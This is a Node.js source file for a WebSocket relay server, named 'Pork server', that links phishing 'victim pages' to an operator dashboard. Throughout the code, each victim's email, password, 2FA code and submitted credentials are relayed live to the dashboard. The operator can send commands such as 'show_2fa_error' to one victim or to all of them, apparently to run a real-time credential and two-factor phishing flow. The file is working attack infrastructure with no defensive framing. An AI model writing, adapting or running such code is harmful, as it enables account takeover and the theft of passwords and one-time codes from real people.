/*
  Pork server — a WebSocket relay between dashboards and victim pages.

  Two kinds of clients connect over the same WebSocket endpoint:
    - victims   (pork.js, running inside the HTML page you serve)
    - dashboard (controller UI, see public/dashboard.html)

  Both pass ?role=victim or ?role=dashboard when they connect.

  Dashboard → server → victim:
    { type:"command", targetId:"V-ABC", action:"show_2fa_error", args:{} }

  Victim → server → dashboards:
    { type:"status", status:{screen,email,password,code,remember,hasPassword} }
    { type:"event",  event:"credentials_submitted", data:{...} }

  The server also broadcasts victim join/leave + full snapshots to dashboards.
*/

const http     = require('http');
const path     = require('path');
const express  = require('express');
const { WebSocketServer } = require('ws');

const app = express();
app.use(express.static(path.join(__dirname, 'public')));
app.get('/dashboard', (_req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));

const server = http.createServer(app);
const wss    = new WebSocketServer({ server });

const victims    = new Map();   // id -> { ws, status, joinedAt }
const dashboards = new Set();
let idCounter = 0;

function makeVictimId() {
  idCounter++;
  return 'V-' + idCounter.toString(36).toUpperCase().padStart(3, '0');
}

function sendJSON(ws, obj) {
  if (ws.readyState === 1) ws.send(JSON.stringify(obj));
}

function broadcastToDashboards(obj) {
  const data = JSON.stringify(obj);
  for (const d of dashboards) if (d.readyState === 1) d.send(data);
}

function listVictims() {
  return Array.from(victims.entries()).map(([id, v]) => ({
    id,
    status: v.status,
    joinedAt: v.joinedAt,
  }));
}

wss.on('connection', (ws, req) => {
  const url  = new URL(req.url || '/', 'http://x');
  const role = url.searchParams.get('role') || 'victim';

  if (role === 'dashboard') {
    dashboards.add(ws);
    sendJSON(ws, { type: 'victims', victims: listVictims() });
    ws.on('message', (data) => {
      let msg = null;
      try { msg = JSON.parse(data.toString()); } catch (_) { return; }
      if (msg && msg.type === 'command') {
        const targets = msg.targetId === '*' ? Array.from(victims.keys()) : [msg.targetId];
        for (const id of targets) {
          const v = victims.get(id);
          if (v) sendJSON(v.ws, { type: 'command', action: msg.action, args: msg.args || {} });
        }
      }
    });
    ws.on('close', () => dashboards.delete(ws));
    return;
  }

  // ---- victim ----
  const id      = makeVictimId();
  const victim  = {
    ws,
    joinedAt: Date.now(),
    status: { screen: 'credentials', email: '', hasPassword: false, password: '', code: '', remember: false },
  };
  victims.set(id, victim);
  sendJSON(ws, { type: 'hello', id });
  broadcastToDashboards({ type: 'victim_joined', id, status: victim.status, joinedAt: victim.joinedAt });

  ws.on('message', (data) => {
    let msg = null;
    try { msg = JSON.parse(data.toString()); } catch (_) { return; }
    if (!msg) return;
    if (msg.type === 'status' && msg.status) {
      victim.status = { ...victim.status, ...msg.status };
      broadcastToDashboards({ type: 'victim_status', id, status: victim.status });
    } else if (msg.type === 'event') {
      broadcastToDashboards({ type: 'victim_event', id, event: msg.event, data: msg.data || {}, at: Date.now() });
    }
  });

  ws.on('close', () => {
    victims.delete(id);
    broadcastToDashboards({ type: 'victim_left', id });
  });
});

const PORT = process.env.PORT || 8080;
server.listen(PORT, () => {
  console.log(`pork-server listening on http://localhost:${PORT}`);
  console.log(`  victim page: http://localhost:${PORT}/pork-login-2fa.html  (drop your HTML into public/)`);
  console.log(`  dashboard:   http://localhost:${PORT}/dashboard`);
});
